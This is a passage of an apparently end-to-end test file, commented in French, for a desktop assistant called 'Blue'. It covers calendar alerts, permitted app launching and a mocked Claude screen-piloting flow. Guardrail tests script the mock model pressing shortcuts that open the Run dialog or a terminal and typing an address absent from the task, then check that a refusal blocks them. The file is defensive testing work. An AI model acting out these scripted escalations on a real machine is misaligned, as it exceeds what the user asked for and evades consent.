        await page.evaluate(() => { window.blue.fermer(); window.blue.etats.forceHidden(); window.blue.regler({ repos: 'hote' }); }); await attendre(900);
        const ileRdv = await page.evaluate(() => { const i = window.blue.ile, r = window.blue.repos ? window.blue.repos() : null, t = document.querySelector('#blueIle .blue-repos'); return { mode: i.mode, repos: r, texte: t ? t.textContent : null, point: !!(t && t.classList.contains('point')), cible: Math.round(i.w.target) + '×' + Math.round(i.h.target) }; });
        await page.evaluate(() => { window.blue.regler({ repos: 'rien' }); }); await attendre(300);
        chk(rdv === attendu && ileRdv.mode === 'hidden' && ileRdv.repos && ileRdv.repos.mode === 'hote' && (attendu ? ileRdv.texte === attendu && !ileRdv.point /* sans point de couleur (04/12/2026, la sobriété) */ && ileRdv.repos.largeur > 80 : /^\d\d:\d\d$/.test(ileRdv.texte || '')) && ileRdv.cible === ileRdv.repos.largeur + '×24' && recus.length === avantRdv,
          'au repos, « Prochain rendez-vous » : la petite île fermée dit l\'heure et le titre du prochain rendez-vous d\'aujourd\'hui, lus sur le poste (sans rendez-vous, l\'heure) ; rien ne part vers l\'IA', { attendu, rdv, ileRdv });
      }
      /* une seconde vérification ne le redit pas */
      await verifier(); await attendre(600);
      const notesAlerte = (await notes()).slice(nAlerte).map(x => x.corps), ditsAlerte = (await reps()).filter(t => /Point avec Lou|Journée sans réunion|Revue du soir/.test(t));
      chk(notesAlerte.length === 1 && /^Dans 1[12] minutes : Point avec Lou à \d\d:\d\d, Salle C$/.test(notesAlerte[0]) && ditsAlerte.length === 1 && /^Dans 1[12] minutes : Point avec Lou, à \d\d:\d\d \(Salle C\)\.$/.test(ditsAlerte[0]) && recus.length === avantAlerte,
        '« prevenir » : quinze minutes avant au plus, une notification et Blue qui le dit, une seule fois ; ni une journée entière, ni un rendez-vous plus lointain ; rien ne part vers l\'IA', { notesAlerte, ditsAlerte, envois: recus.length - avantAlerte });
      const avantQ = recus.length; await dire('Quelle est la capitale du Pérou ?');
      const partiAlerte = recus.slice(avantQ).join('\n');
      chk(ditsAlerte.length === 1 && recus.length > avantQ && !/Point avec Lou|Salle C/.test(partiAlerte), 'ce que l\'agenda vient dire reste sur le poste : la question suivante part vers l\'IA sans lui', { dit: ditsAlerte.length, appels: recus.length - avantQ, fuite: /Point avec Lou|Salle C/.test(partiAlerte) });
      /* 0 : il ne prévient pas ; sans la clé : dix minutes avant */
      const cafe = ics('cafe.ics', [['UID:k1', 'DTSTART:' + local(Date.now() + 6 * 6e4), 'SUMMARY:Café avec Sam']]), nCafe = (await notes()).length;
      reglage({ agenda: [cafe], prevenir: 0 }); await verifier(); await attendre(800);
      const sansAlerte = (await notes()).slice(nCafe).length + (await reps()).filter(t => /Café avec Sam/.test(t)).length;
      reglage({ agenda: [cafe] }); await verifier(); await ditEnEntier(/Café avec Sam/);
      const parDefaut = (await notes()).slice(nCafe).map(x => x.corps);
      chk(sansAlerte === 0 && parDefaut.length === 1 && /^Dans [56] minutes : Café avec Sam à \d\d:\d\d$/.test(parDefaut[0]), '« prevenir » à 0 : rien ; sans la clé, il prévient dix minutes avant', { sansAlerte, parDefaut });
      /* pendant une concentration : la notification part à l'heure, Blue le dit à la fin */
      r = await dire('Concentre-moi 5 minutes'); await attendre(3000);
      const visio = ics('visio.ics', [['UID:i1', 'DTSTART:' + local(Date.now() + 9 * 6e4), 'SUMMARY:Visio avec Inès']]), nVisio = (await notes()).length;
      reglage({ agenda: [visio], prevenir: 15 }); await verifier(); await attendre(1500);
      const notesVisio = (await notes()).slice(nVisio).map(x => x.corps), pendantVisio = (await reps()).filter(t => /Visio avec Inès/.test(t)).length, discretVisio = await discretDe();
      await page.evaluate(() => window.blue.ouvrir()); await attendre(600);
      await dire('Arrête la concentration'); await ditEnEntier(/Visio avec Inès/);
      const apresVisio = await reps(), arretVisio = apresVisio.findIndex(t => /j'arrête la concentration/.test(t)), ditVisio = apresVisio.findIndex(t => /^Dans [89] minutes : Visio avec Inès/.test(t));
      chk(discretVisio.discret === true && notesVisio.length === 1 && /Visio avec Inès/.test(notesVisio[0]) && !pendantVisio && arretVisio >= 0 && ditVisio > arretVisio, 'pendant une concentration, seule la notification part à l\'heure ; Blue le dit quand elle s\'arrête', { discretVisio, notesVisio, pendantVisio, arretVisio, ditVisio });
      await page.evaluate(() => window.blueBureau.sansRdv ? window.blueBureau.sansRdv() : null);
      reglage();
    }

    console.log('═══ LES APPLICATIONS PERMISES');
    const rApp = await dire('Ouvre la calculatrice');
    const avantLancer = await app.evaluate(() => (global.blueEtat.lances || []).slice());
    const carteApp = await page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(); return c ? c.textContent : ''; });
    r = await confirmer();
    const lancees = await app.evaluate(() => (global.blueEtat.lances || []).slice());
    chk(/J'ouvre cette application/.test(rApp) && /Calculatrice/.test(carteApp) && !avantLancer.length && lancees.join() === 'Calculatrice' && /Calculatrice s'ouvre/.test(r), '« ouvre la calculatrice » : une carte d\'abord, rien n\'est lancé ; après « Ouvrir », le processus principal la lance', { rApp, carteApp, avantLancer, lancees, r });
    /* une application que la liste n'a pas : avec l'IA réglée de la suite, elle essaie d'abord (le 21/11/2026 : « le logiciel
       des mails » est Outlook) ; rien n'est lancé sans carte */
    const liste = await dire('Quelles applications peux-tu ouvrir ?'), avantApp = recus.length, lancesApp = await app.evaluate(() => (global.blueEtat.lances || []).length), autreApp = await dire('Lance l\'application Photoshop');
    const apresApp = await app.evaluate((e, n) => (global.blueEtat.lances || []).slice(n), lancesApp);
    chk(/Je peux ouvrir : Calculatrice, Word/.test(liste) && recus.length === avantApp + 1 && /<demande>Lance l'application Photoshop<\/demande>/.test(recus[recus.length - 1] || '') && !apresApp.length && !/J'ouvre cette application/.test(autreApp),
      'il dit les applications permises ; une autre, avec l\'IA, lui est demandée d\'abord, et rien n\'est lancé', { liste, autreApp, apresApp, envois: recus.length - avantApp });
    const pont = await page.evaluate(async () => { const out = []; for (const [i, nom] of [[0, 'Word'], [7, 'Calculatrice'], [0, 'notepad']]) { try { await window.bureau.applications.lancer(i, nom); out.push('accepté'); } catch (e) { out.push('refusé'); } } return out; });
    const toujours = await app.evaluate(() => (global.blueEtat.lances || []).slice());
    chk(pont.every(x => x === 'refusé') && toujours.join() === 'Calculatrice', 'le processus principal refuse une application hors des réglages, ou dont le numéro et le nom ne vont pas ensemble', { pont, toujours });

    console.log('═══ « QUE SAIS-TU FAIRE ? » SUR LE BUREAU (I52)');
    {
      /* calculé sur le poste, depuis l'aide de chaque outil du bureau : ce qui est permis ici (les applications et les
         destinations des réglages, rien d'autre), ce qui est prêt (l'agenda posé dans Documents), et le pilotage « à
         régler », avec la marche à suivre : sans clé de Claude, puis aussi avec une adresse refusée dans les réglages ; ni
         les outils décrits au seul modèle, ni la question fréquente écrite à la main ; rien ne part, ni vers l'IA, ni vers
         Claude */
      await page.evaluate(() => { window.__routeSF = null; document.addEventListener('blue:route', e => { window.__routeSF = e.detail; }); });
      const avantSF = recus.length, claudeSF = claude.requetes.length;
      const savoir = async () => {
        /* la liste entière (depuis le 02/12/2026, « que sais-tu faire ? » dit l'essentiel, plus bas) */
        await dire('Tout ce que tu sais faire'); await repFinie(/il se pose dans le champ\./, 30000);
        return page.evaluate(() => { const x = [...document.querySelectorAll('#blueIle .blue-rep')].pop(); return { texte: x ? ((x.querySelector('.blue-txt') || {}).textContent || '') : '', exemples: x ? [...x.querySelectorAll('[data-poser]')].map(b => b.textContent) : [], route: window.__routeSF }; });
      };
      const sf = await savoir();
      /* « Copier » sous cette longue réponse : son texte tel qu'il se lit, dans le presse-papiers du système, par le processus principal */
      const copierSF = await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-rep')].pop().querySelector('.blue-copier'); if (b) b.click(); return !!b; }); await attendre(500);
      const copieSF = await app.evaluate(() => global.blueEtat.copie), copieDit = await page.evaluate(() => (([...document.querySelectorAll('#blueIle .blue-copier')].pop() || {}).dataset || {}).l);
      chk(copierSF && copieSF === sf.texte && copieDit === 'Copié', '« Copier » sous une longue réponse : son texte tel qu\'il se lit va dans le presse-papiers du système', { copierSF, copieDit, copie: String(copieSF || '').slice(0, 80) });
      reglage({ pilote: Object.assign({}, BASE.pilote, { url: 'http://exemple.com' }) });
      const sfAdresse = await savoir();
      reglage();
      const titresSF = ['chercher un mot dans le contenu de vos fichiers', 'dire ce que vous avez copié', 'faire le point de votre journée', 'suivre une réunion de votre agenda', 'ranger un fichier que vous déposez sur moi', 'préparer une réunion Teams ou un rendez-vous dans votre agenda', 'fabriquer un document Word ou une présentation PowerPoint', 'préparer un courriel avec ses pièces jointes', 'lire vos fichiers (dans Documents)', 'ranger votre bureau, ou un dossier permis, par type de fichier', 'programmer des rappels', 'me faire discret le temps de votre concentration', 'ouvrir les applications permises (Calculatrice, Word et Bloc-notes), après votre accord', 'lire votre agenda', 'ouvrir vos sites et raccourcis (Messagerie)'];
      const jamaisSF = ['Excel', 'Paint', 'Explorateur de fichiers', 'Firefox', 'LibreOffice', 'Éditeur de texte', 'nouveau fichier texte', 'ajouter une ligne', 'renommer un fichier', 'un ou plusieurs fichiers', 'en voyant l\'écran', 'de la personne', 'J\'ouvre vos applications et vos sites'];
      const ligneApplicationsSF = sf.texte.split('\n').find(l => /ouvrir les applications permises/.test(l)) || '';
      const applicationsPermisesSF = /ouvrir les applications permises \(Calculatrice, Word et Bloc-notes\)/.test(ligneApplicationsSF)
        && !/Outlook|Firefox|Excel|Paint|LibreOffice/.test(ligneApplicationsSF);
      /* une chose par ligne (le propriétaire, 14/11/2026 : en une phrase de 2 000 caractères, la liste ne se lisait pas) */
      chk(/^Voici ce que je sais faire ici :\n• /.test(sf.texte) && sf.texte.split('\n').filter(l => /^• /.test(l)).length > 20 && titresSF.every(t => sf.texte.includes(t)) && !jamaisSF.some(t => sf.texte.includes(t)) && applicationsPermisesSF
        && /\nÀ régler sur ce poste :\n(?:• dans votre navigateur \(Chrome, Edge\)[^\n]*\(installez l'extension « Blue pour le navigateur », puis dites « relie mon navigateur »\)\n)• faire à votre place, sur l'écran, ce qu'aucun de mes outils ne fait : manier une application, remplir un formulaire, enregistrer un document \(« prends la main et … », avec Claude, une tâche à la fois, après votre accord\) \(posez la clé d'NVIDIA \(« nvapi-… »\) ou de Google \(« AQ\.… »\) dans le fichier \.blue\/ia\.cle de votre dossier personnel, ou celle de Claude dans \.blue\/pilote\.cle\)\nChoisissez un exemple/.test(sf.texte)
        /* l'essentiel d'abord (aide.vedette, 02/12/2026) : les exemples de Windows, des fichiers, des rappels, des documents, du courriel */
        && sf.exemples.length === 6 && sf.exemples.includes('Mets le mode sombre') && sf.exemples.includes('Un Word depuis un fichier')
        && !!sf.route && sf.route.route === 'local' && sf.route.prive === true
        && /\(posez la clé d'NVIDIA \(« nvapi-… »\) ou de Google \(« AQ\.… »\) dans le fichier \.blue\/ia\.cle de votre dossier personnel, ou celle de Claude dans \.blue\/pilote\.cle, et l'adresse du service, à la ligne « pilote » des réglages, doit être en https, ou en http sur cet ordinateur\)/.test(sfAdresse.texte)
        && recus.length === avantSF && claude.requetes.length === claudeSF,
        '« que sais-tu faire ? » sur le bureau : une chose par ligne ; la réponse vient du poste, depuis l\'aide de chaque outil, avec ce qui est permis ici seulement, ses exemples, et le pilotage à régler (sans clé, puis avec une adresse refusée) ; rien ne part', { sf, ligneApplicationsSF, applicationsPermisesSF, adresse: sfAdresse.texte, envois: recus.length - avantSF, claude: claude.requetes.length - claudeSF });
    }

    console.log('═══ LE PILOTAGE DE L\'ÉCRAN (CLAUDE)');
    {
      /* le processus d'aide du système (PowerShell et SendInput, Python et XTest, JXA) démarre et répond ; il sert aussi
         à bouger la souris « à la main », pour reprendre la main plus bas */
      let aide = null, position = '';
      try { aide = new (require(path.join(__dirname, '..', 'bureau', 'ecran.cjs')).Ecran)(); position = String((await aide.envoyer({ f: 'position' })).p || ''); } catch (e) { position = 'erreur : ' + (e && e.message || e); }
      chk(/^-?\d+,-?\d+$/.test(position), 'le processus d\'aide du pilotage démarre sur ce système et répond (la position du curseur)', position);
      const envoisIA = recus.length;
      /* sans clé : il dit comment la poser, et rien ne part */
      r = await dire('Prends la main et remplis le formulaire de la fenêtre d\'essai');
      chk(/^Pour agir dans une application, je dois voir l'écran/.test(r) && /la clé d'NVIDIA \(« nvapi-… »\) ou de Google \(« AQ\.… »\) dans le fichier \.blue\/ia\.cle/.test(r) && /celle de Claude dans \.blue\/pilote\.cle/.test(r) && !claude.requetes.length, 'sans aucune clé : il dit où poser celle d\'NVIDIA (qui sert aussi à la discussion), ou celle de Claude, et rien ne part', r);
      /* la clé, dans le dossier personnel (jamais dans blue.json ni dans la page) */
      fs.mkdirSync(path.join(tmp, '.blue'), { recursive: true }); fs.writeFileSync(path.join(tmp, '.blue', 'pilote.cle'), 'cle-pilote-secrete\n');
      /* une fenêtre d'essai : un champ et un bouton, qui notent ce qu'ils reçoivent */
      /* dans la zone de travail, sous la fenêtre de Blue : sous Windows, la barre des tâches, toujours devant, prendrait
         un clic qui tombe dessus (un écran de 768 pixels de haut en CI) */
      const geo = await app.evaluate(async ({ BrowserWindow, screen }) => {
        const d = screen.getPrimaryDisplay(), wa = d.workArea;
        const w = new BrowserWindow({ x: wa.x + 20, y: Math.max(wa.y, Math.min(wa.y + 460, wa.y + wa.height - 280)), width: 460, height: 260, show: true, alwaysOnTop: true, webPreferences: { contextIsolation: true } });
        await w.loadURL('data:text/html;charset=utf-8,' + encodeURIComponent('<!doctype html><body style="margin:0;font:16px sans-serif;background:#fff"><input id=champ style="position:absolute;left:30px;top:40px;width:300px;height:30px"><button id=valider style="position:absolute;left:30px;top:120px;width:160px;height:44px">Valider</button><script>window.vu=[];champ.addEventListener("mousedown",()=>vu.push("champ"));valider.addEventListener("mousedown",()=>vu.push("valider:bas"));valider.addEventListener("click",()=>vu.push("valider"))</script></body>'));
        global.essaiFenetre = w; await new Promise(r => setTimeout(r, 500));
        const b = w.getContentBounds();
        return { champ: [b.x + 180, b.y + 55], valider: [b.x + 110, b.y + 142], ecran: [d.size.width, d.size.height], zone: [wa.x, wa.y, wa.width, wa.height], echelle: d.scaleFactor };
      });
      /* le scénario : cliquer dans le champ et y écrire (avec des accents), cliquer « Valider », demander l'accord
         d'envoyer et regarder l'écran, puis finir ; les coordonnées sont celles de la capture que Claude reçoit */
      let taille = null;
      const versCapture = p => [Math.round(p[0] * taille[0] / geo.ecran[0]), Math.round(p[1] * taille[1] / geo.ecran[1])];
      claude.scenario = (tour, o) => {
        if (tour === 0) { const m = /(\d+) × (\d+) pixels/.exec(JSON.stringify(o.messages[0].content)); taille = m ? [+m[1], +m[2]] : [geo.ecran[0], geo.ecran[1]]; return [{ type: 'text', text: 'Je remplis le champ.' }, action(1, 'left_click', { coordinate: versCapture(geo.champ) }), action(2, 'type', { text: 'Blue a écrit ici' }), action(3, 'left_click', { coordinate: versCapture(geo.valider) })]; }
        if (tour === 1) return [{ type: 'tool_use', id: 'toolu_4', name: 'demander_accord', input: { action: 'envoyer le formulaire' } }, action(5, 'screenshot')];
        return [{ type: 'text', text: 'J\'ai rempli le champ et cliqué sur Valider ; le formulaire est envoyé.' }];
      };
      r = await dire('Prends la main et remplis le formulaire de la fenêtre d\'essai');
      const carteP = /Je prends la main sur votre écran/.test(r) && /captures d'écran partent vers Claude/.test(r) && /Échap/.test(r), avantCommencer = claude.requetes.length;
      const ok = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (ok) await ok.evaluate(b => b.click());
      /* pendant la tâche : le halo plein écran, Blue hors des captures, sans le clavier ; puis la carte de l'accord */
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /Je peux envoyer le formulaire/.test(x.textContent)), null, { timeout: 20000 }).catch(() => {});
      const pendant = await app.evaluate(({ BrowserWindow }) => { const w = BrowserWindow.getAllWindows(); return { halo: !!(global.blueEtat.pilote && global.blueEtat.pilote.halo), fenetres: w.length, protege: w.some(x => x.isContentProtected() && !/#seul$/.test(x.webContents.getURL())) }; });
      const premiere = claude.requetes[0] || { corps: {} }, c0 = premiere.corps, outils = c0.tools || [];
      const image = ((c0.messages || [])[0] || { content: [] }).content.find(x => x.type === 'image');
      chk(carteP && avantCommencer === 0 && claude.requetes.length >= 2 && premiere.cle === 'cle-pilote-secrete' && /\/v1\/messages/.test(premiere.chemin) && c0.model === 'claude-opus-5-5'
        && outils.some(x => x.type === 'computer_toolset_20260801' && !x.name && !x.display_width_px) && outils.some(x => x.name === 'demander_accord') && image && image.source && image.source.media_type === 'image/jpeg' && image.source.data.length > 500 && /remplis le formulaire/.test(JSON.stringify(c0.messages[0])),
        '« prends la main et … » : une carte d\'abord, rien ne part avant « Commencer » ; puis le toolset de Claude (sans nom ni taille), demander_accord, une capture JPEG et la tâche, avec la clé du poste', { carteP, avantCommencer, n: claude.requetes.length, cle: premiere.cle, chemin: premiere.chemin, outils: outils.map(x => x.type || x.name) });
      const vu = await app.evaluate(async () => global.essaiFenetre.webContents.executeJavaScript('({ vu: window.vu, valeur: document.getElementById("champ").value })'));
      const r1 = (claude.requetes[1] || { corps: {} }).corps, res = ((r1.messages || []).slice(-1)[0] || { content: [] }).content;
      const entrees = await app.evaluate(() => global.blueEtat.pilote ? global.blueEtat.pilote.entrees.length : 0);
      chk((REEL ? vu.vu.includes('champ') && vu.valeur === 'Blue a écrit ici' && vu.vu.includes('valider') : entrees > 4)
        && res.length === 3 && res.every((x, i) => x.type === 'tool_result' && x.tool_use_id === 'toolu_' + (i + 1) && x.toolset_name === 'computer' && x.content === 'OK'),
        REEL ? 'les actions arrivent pour de vrai dans la fenêtre d\'essai (le clic dans le champ, le texte et ses accents, le clic sur « Valider ») ; chacune a sa réponse, avec toolset_name' : 'les actions sont jouées (notées en essai) ; chacune a sa réponse, avec toolset_name', { vu, entrees, geo, taille, res: res.map(x => [x.tool_use_id, x.toolset_name, x.content]) });
      chk(pendant.halo === true && pendant.fenetres >= 3 && (process.platform === 'linux' || pendant.protege), 'pendant la tâche, le halo fait le tour de l\'écran (une fenêtre à part)' + (process.platform === 'linux' ? '' : ', et Blue n\'est pas dans les captures'), pendant);
      r = await confirmer();
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /formulaire est envoyé/.test(x.textContent)), null, { timeout: 15000 }).catch(() => {});
      const r2 = (claude.requetes[2] || { corps: {} }).corps, accord = ((r2.messages || []).slice(-1)[0] || { content: [] }).content[0] || {};
      const fin = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
      const apres = await app.evaluate(({ BrowserWindow }) => ({ halo: !!(global.blueEtat.pilote && global.blueEtat.pilote.halo), fenetres: BrowserWindow.getAllWindows().length, protege: BrowserWindow.getAllWindows().some(x => x.isContentProtected() && !/#seul$/.test(x.webContents.getURL())) }));
      const pageSait = await page.evaluate(async () => { try { return JSON.stringify([await window.bureau.config(), await window.bureau.pilote.etat()]); } catch (e) { return 'absent'; } });
      chk(accord.tool_use_id === 'toolu_4' && !accord.toolset_name && /d'accord/.test(accord.content) && /formulaire est envoyé/.test(fin) && apres.halo === false && apres.fenetres === pendant.fenetres - 1 && !apres.protege && !/cle-pilote-secrete/.test(pageSait) && recus.length === envoisIA,
        'l\'accord demandé en route passe par une carte (« Oui » part à Claude) ; à la fin, il dit ce qui est fait, le halo s\'éteint, Blue revient ; la clé n\'est jamais dans la page, et rien ne part vers l\'IA de la discussion', { accord, fin, apres, envoisIA: recus.length - envoisIA });
      /* le compte de la tâche (I27) : derrière un autre service que l'API de Claude (pilote.url), le cache est demandé à
         chaque tour, sans bêta ni budget (pilote.budget ne vaut que sur l'API de Claude) ; la fin dit les 4 actions (la
         capture comprise), les 2 captures parties (la première, celle du screenshot), les jetons des trois tours, et le
         prix des réglages (pilote.prix) ; le processus principal le garde pour les essais */
      /* le bilan se lit écrit jusqu'à ses gestes (sur un poste plus lent que la CI, « Ce que j'ai fait » s'écrivait encore) */
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /formulaire est envoyé[^]*Pour cette tâche :[^]*\$\.[^]*Ce que j'ai fait : • \S/.test(x.textContent)), null, { timeout: 15000 }).catch(() => {});
      const finCompte = ((await reps()).filter(t => /formulaire est envoyé/.test(t)).pop() || '').replace(/\s+/g, ' ');
      const bilans = await app.evaluate(() => (global.blueEtat.pilote.bilans || []).slice()), b0 = bilans[0] || {}, j0 = b0.jetons || {}, rqF = claude.requetes.slice(0, 3);
      chk(rqF.length === 3 && rqF.every(q => cacheDemande(q.corps) && !q.beta && !q.corps.fallbacks && !(q.corps.output_config || {}).task_budget)
        && b0.fin === 'fait' && b0.actions === 4 && b0.captures === 2 && j0.entree === 4500 && j0.ecriture === 9000 && j0.lecture === 180000 && j0.sortie === 1200 && b0.cout && Math.abs(b0.cout.montant - 0.123) < 1e-9 && b0.cout.devise === '$'
        && / le formulaire est envoyé\. Pour cette tâche : 4 actions, 2 captures envoyées, environ 190 000 jetons lus, dont 180 000 en cache, et 1 200 écrits, soit environ 0,12 \$\. Ce que j'ai fait : • \S/.test(finCompte),
        'à la fin, il dit ce que la tâche a demandé (« 4 actions, 2 captures envoyées, environ 190 000 jetons lus, dont 180 000 en cache, et 1 200 écrits ») et son prix, celui des réglages, puis ce qu\'il a fait, geste par geste ; derrière un autre service que l\'API de Claude, le cache est demandé à chaque tour, sans bêta ni budget', { finCompte, bilan: b0, cache: rqF.map(q => cacheDemande(q.corps)), betas: rqF.map(q => q.beta), budgets: rqF.map(q => (q.corps.output_config || {}).task_budget) });
      /* un « Non » arrête le tour : Claude demande l'accord et met dans le même tour le clic sur « Valider », puis une
         seconde demande ; la personne refuse : le clic n'est ni joué (la fenêtre d'essai ne le voit pas) ni noté (en
         essai), la seconde demande n'est pas posée, et Claude reçoit pour chacun une erreur qui dit le refus */
      await app.evaluate(() => global.essaiFenetre.webContents.executeJavaScript('window.vu = []; true'));
      const avantNon = claude.requetes.length, notesAvantNon = await app.evaluate(() => global.blueEtat.pilote.entrees.length);
      claude.scenario = tour => tour === 0
        ? [{ type: 'tool_use', id: 'toolu_n1', name: 'demander_accord', input: { action: 'publier le formulaire' } }, action('n2', 'left_click', { coordinate: versCapture(geo.valider) }), { type: 'tool_use', id: 'toolu_n3', name: 'demander_accord', input: { action: 'fermer la fenêtre' } }]
        : [{ type: 'text', text: 'Vous avez refusé : je ne publie pas le formulaire.' }];
      r = await dire('Prends la main et valide le formulaire de la fenêtre d\'essai');
      const carteNon = /Je prends la main sur votre écran/.test(r);
      const okNon = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okNon) await okNon.evaluate(b => b.click());
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /Je peux publier le formulaire/.test(x.textContent)), null, { timeout: 20000 }).catch(() => {});
      const non = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]', { timeout: 8000 }).catch(() => null);
      if (non) await non.evaluate(b => b.click());
      /* la fin en entier, son compte compris (il ne compte aucune action) */
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /je ne publie pas le formulaire\.[^]*Pour cette tâche :[^]*\$\./.test(x.textContent)), null, { timeout: 15000 }).catch(() => {});
      const finNon = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
      const seconde = await page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /Je peux fermer la fenêtre/.test(x.textContent)));
      const resNon = (((claude.requetes[avantNon + 1] || { corps: {} }).corps.messages || []).slice(-1)[0] || { content: [] }).content || [];
      const [accordNon, clicNon, accord2] = ['toolu_n1', 'toolu_n2', 'toolu_n3'].map(id => (Array.isArray(resNon) && resNon.find(x => x.tool_use_id === id)) || {});
      const vuNon = (await app.evaluate(() => global.essaiFenetre.webContents.executeJavaScript('window.vu'))) || [];
      const notesNon = await app.evaluate(() => global.blueEtat.pilote.entrees.length) - notesAvantNon;
      chk(carteNon && !!non && /refuse/.test(accordNon.content) && !accordNon.is_error && clicNon.is_error === true && clicNon.toolset_name === 'computer' && /^Non jouée/.test(clicNon.content) && accord2.is_error === true && /refusé/.test(accord2.content) && !seconde
        && !vuNon.length && !notesNon && /je ne publie pas le formulaire/.test(finNon) && !/\d+ actions?\b/.test(finNon),
        'un « Non » arrête le tour : le clic que Claude a mis après sa demande n\'est ni joué ni noté, une seconde demande n\'est pas posée, et chacun reçoit une erreur qui dit le refus', { carteNon, non: !!non, resultats: Array.isArray(resNon) ? resNon.map(x => [x.tool_use_id, x.toolset_name, x.is_error, x.content]) : resNon, seconde, vu: vuNon, notes: notesNon, finNon });
      /* les garde-fous (I37), par la même carte que demander_accord : Claude clique dans le champ, presse le raccourci du
         système qui ouvre une invite ou un terminal, puis tape ; la personne refuse : ni le raccourci ni la frappe ne
         partent (ni notés en essai), et Claude reçoit une erreur qui le dit. Puis il tape une adresse de courriel absente
         de la tâche : une carte, « Oui », et l'action est jouée ; reprise après un nouveau clic, elle n'est plus
         redemandée, et arrive dans le champ (sous Linux et Windows, pour de vrai) */
      const RAC = process.platform === 'win32' ? ['super+r', /^Je peux ouvrir la fenêtre Exécuter de Windows \(Windows\+R\), qui lance des commandes \?/] : process.platform === 'darwin' ? ['cmd+space', /^Je peux ouvrir Spotlight \(Cmd\+Espace\)/] : ['ctrl+alt+t', /^Je peux ouvrir un terminal \(Ctrl\+Alt\+T\) \?/];
      const ADR = /^Je peux taper l'adresse de courriel « inconnu@ailleurs\.fr », qui n'est pas dans votre tâche \?/;
      await app.evaluate(() => global.essaiFenetre.webContents.executeJavaScript('window.vu = []; document.getElementById("champ").value = ""; true'));
      const avantG = claude.requetes.length, notesAvantG = await app.evaluate(() => global.blueEtat.pilote.entrees.length), repsAvantG = (await reps()).length;
      claude.scenario = tour => tour === 0 ? [action('r0', 'left_click', { coordinate: versCapture(geo.champ) }), action('r1', 'key', { text: RAC[0] }), action('r2', 'type', { text: 'bonjour' })]
        : tour === 1 ? [action('r3', 'type', { text: 'inconnu@ailleurs.fr' })]
        : tour === 2 ? [action('r4', 'left_click', { coordinate: versCapture(geo.champ) }), action('r5', 'key', { text: 'ctrl+a' }), action('r6', 'type', { text: 'inconnu@ailleurs.fr' })]
        : [{ type: 'text', text: 'J\'ai écrit l\'adresse dans le champ.' }];
      r = await dire('Prends la main et écris une adresse dans la fenêtre d\'essai');
      const okG = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okG) await okG.evaluate(b => b.click());
      await page.waitForFunction(s => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => new RegExp(s).test(x.textContent)), RAC[1].source, { timeout: 20000 }).catch(() => {});
      const nonG = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]', { timeout: 8000 }).catch(() => null);
      const carteRac = (await reps()).slice(repsAvantG).some(t => RAC[1].test(t));
      if (nonG && carteRac) await nonG.evaluate(b => b.click());
      await page.waitForFunction(s => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => new RegExp(s).test(x.textContent)), ADR.source, { timeout: 20000 }).catch(() => {});
      /* avant le « Oui » : rien d'autre que le clic n'est parti (en essai, aucune touche ni frappe notée) */
      const entreesG = await app.evaluate((e, n) => global.blueEtat.pilote.entrees.slice(n), notesAvantG);
      const ouiG = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      const carteAdr = (await reps()).slice(repsAvantG).some(t => ADR.test(t));
      if (ouiG && carteAdr) await ouiG.evaluate(b => b.click());
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /J'ai écrit l'adresse dans le champ\.[^]*Pour cette tâche :/.test(x.textContent)), null, { timeout: 20000 }).catch(() => {});
      const lesRepsG = (await reps()).slice(repsAvantG), finG = lesRepsG.some(t => /J'ai écrit l'adresse dans le champ/.test(t)), cartesG = lesRepsG.filter(t => /^Je peux /.test(t));
      const champG = await app.evaluate(() => global.essaiFenetre.webContents.executeJavaScript('({ vu: window.vu, valeur: document.getElementById("champ").value })'));
      const notesG = await app.evaluate((e, n) => global.blueEtat.pilote.entrees.slice(n), notesAvantG);
      const resDe = k => ((((claude.requetes[avantG + k] || { corps: {} }).corps.messages || []).slice(-1)[0] || { content: [] }).content) || [];
      const deG = (k, id) => (Array.isArray(resDe(k)) && resDe(k).find(x => x.tool_use_id === 'toolu_' + id)) || {};
      const [g0, g1, g2, g3, g6] = [[1, 'r0'], [1, 'r1'], [1, 'r2'], [2, 'r3'], [3, 'r6']].map(([k, id]) => deG(k, id));
      chk(carteRac && !!nonG && carteAdr && !!ouiG && finG && cartesG.length === 2 && claude.requetes.length === avantG + 4
        && g0.content === 'OK' && g1.is_error === true && g1.toolset_name === 'computer' && /^Non jouée : la personne refuse ce raccourci/.test(g1.content) && g2.is_error === true && /plus tôt dans ce tour/.test(g2.content)
        && g3.content === 'OK' && !g3.is_error && g6.content === 'OK'
        && (REEL ? champG.vu.includes('champ') && champG.valeur === 'inconnu@ailleurs.fr'
          : entreesG.every(c => /^(bouger|bouton|souris)$/.test(c.f)) && notesG.filter(c => c.f === 'texte').map(c => c.t).join() === 'inconnu@ailleurs.fr,inconnu@ailleurs.fr'),
